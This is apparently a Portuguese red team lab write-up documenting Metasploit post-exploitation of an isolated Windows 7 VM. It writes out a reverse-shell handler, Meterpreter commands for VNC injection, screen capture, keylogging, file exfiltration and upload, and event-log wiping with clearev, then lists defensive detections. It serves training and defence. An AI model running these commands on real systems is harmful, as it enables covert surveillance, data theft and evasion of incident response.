# 🛡️ Lab Red Team: Pós-Exploração, Controle Remoto (VNC/Screenshare) e Exfiltração em Windows 7

> ⚠️ **Aviso Legal:** Este laboratório foi realizado exclusivamente para fins educacionais em um ambiente virtualizado, isolado e controlado. Nunca execute técnicas ofensivas em sistemas sem autorização prévia e formal.

![Controle Remoto via TightVNC e Meterpreter](img/00-capa-vnc-espelhamento.png)

## 🎯 Objetivo
Simular o ciclo completo de pós-exploração após o comprometimento inicial de uma estação de trabalho Windows 7, demonstrando o estabelecimento de acesso reverso, injeção de agente VNC para controle visual, transmissão de tela em tempo real (*screenshare*), monitoramento de teclado (*keylogger*), transferência bidirecional de arquivos (exfiltração e entrega), limpeza de rastros (Anti-Forense) e contramedidas defensivas (Blue Team).

---

## 🖥️ Topologia e Ambiente do Laboratório
* **Rede:** VirtualBox Host-Only (`192.168.56.0/24`)
* **Atacante:** Kali Linux (`192.168.56.102`)
* **Alvo (Vítima):** Windows 7 — Hostname: `anderson-pc` (`192.168.56.104`)
* **Ferramentas:** Metasploit Framework (`msfconsole` / `Meterpreter`), TightVNC.

---

## 🚀 Passo a Passo da Execução

### 1. Estabelecimento de Acesso Reverso (Handler)
Com o payload reverso previamente entregue ao alvo, configuramos o *listener* no Metasploit para receber a conexão na porta `4444`:

```bash
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 4444
run
```
* **Resultado:** Sessão `Meterpreter session 1` estabelecida entre `192.168.56.102:4444` e `192.168.56.104:49167`.

![Abertura da sessão Meterpreter](img/01-meterpreter-session.png)

---

### 2. Controle Visual e Espionagem (VNC, Screenshare e Keylogger)
Com o controle da máquina via Meterpreter, injetamos um agente VNC reverso, transmitimos a tela em tempo real via navegador (`screenshare`) e iniciamos a captura de teclas digitadas pelo usuário:

```text
meterpreter > run vnc
meterpreter > screenshare
meterpreter > keyscan_start
meterpreter > keyscan_dump
```
* **Resultado VNC & Keylogger:** O agente VNC foi enviado para `C:\Users\Anderson\AppData\Local\Temp\` conectando na porta `4545` (abrindo a interface gráfica da vítima via TightVNC), e o *keylogger* capturou com sucesso a digitação realizada pelo usuário no Bloco de Notas (`"meu nome is Anderson"`).
* **Resultado Screenshare:** O comando abriu o player web do Metasploit exibindo a tela do alvo (`192.168.56.104`) em tempo real no navegador do Kali Linux.

![Injeção VNC e Keyscan Dump](img/02-vnc-keyscan-clearev.png)
![Transmissão de tela em tempo real via comando screenshare](img/02b-meterpreter-screenshare.png)

---

### 3. Enumeração, Exfiltração e Entrega de Arquivos (Ingress/Exfiltration)
Navegamos pelos diretórios do perfil do usuário (`C:\Users\Anderson\Documents`) para localizar arquivos sensíveis, exfiltrá-los para o Kali Linux e enviar um arquivo externo para a máquina alvo (técnica MITRE ATT&CK **T1105 - Ingress Tool Transfer**):

```text
meterpreter > cd C:\Users\Anderson\Documents
meterpreter > search -d C:/Users -f *.txt
meterpreter > download C:/Users/Anderson/Documents/teste.txt
meterpreter > upload ./comandos_kali.txt C:/Users/Anderson/Documents
```
* **Exfiltração (`download`):** O arquivo `teste.txt` (19 bytes) foi localizado e baixado integralmente para `/home/anderson/teste.txt`.
* **Entrega (`upload`):** O arquivo `comandos_kali.txt` (2 KB) foi enviado do Kali Linux para `C:\Users\Anderson\Documents\comandos_kali.txt`.

![Busca e download de arquivo no Meterpreter](img/03-meterpreter-exfiltracao.png)
![Upload de arquivo no Meterpreter](img/04-meterpreter-upload.png)
![Confirmação dos arquivos na máquina alvo Windows 7](img/05-win7-documents-alvo.png)

---

### 4. Limpeza de Rastros (Anti-Forense)
Para dificultar a análise de incidentes pelo time de defesa, os logs de eventos do Windows foram limpos diretamente via Meterpreter:

```text
meterpreter > clearev
```
* **Resultado:** Foram apagados **211** registros de *Application*, **432** de *System* e **149** de *Security*.

---

## 🛡️ Mitigação e Defesa (Visão Blue Team)

Para detectar e bloquear as técnicas exploradas neste laboratório, recomenda-se:

1. **Descontinuação de Sistemas Legados:** O Windows 7 atingiu o fim do suporte (*End of Life*) e não recebe correções de segurança. Migrar para sistemas suportados (Windows 10/11) com *Windows Defender* e *AMSI* ativos bloqueia payloads padrão do Metasploit.
2. **Detecção de Limpeza de Logs (`clearev`):** Monitorar o **Event ID 1102** (Windows Security Log) e **Event ID 104** (System Log), que disparam alertas imediatos quando os logs de auditoria são limpos.
3. **Monitoramento de Execução em Diretórios Temporários:** Configurar regras no EDR/Sysmon (**Event ID 1**) para alertar sobre executáveis criados e iniciados a partir de `AppData\Local\Temp` ou `Users\Public`.
4. **Segmentação e Firewall (Egress Filtering):** Restringir conexões de saída (*outbound*) em portas não padrão (como `4444` e `4545`) para impedir shells reversas.
5. **Prevenção contra Exfiltração (DLP):** Implementar políticas de *Data Loss Prevention* e monitoramento de tráfego de rede anômalo para identificar transferências não autorizadas de arquivos.
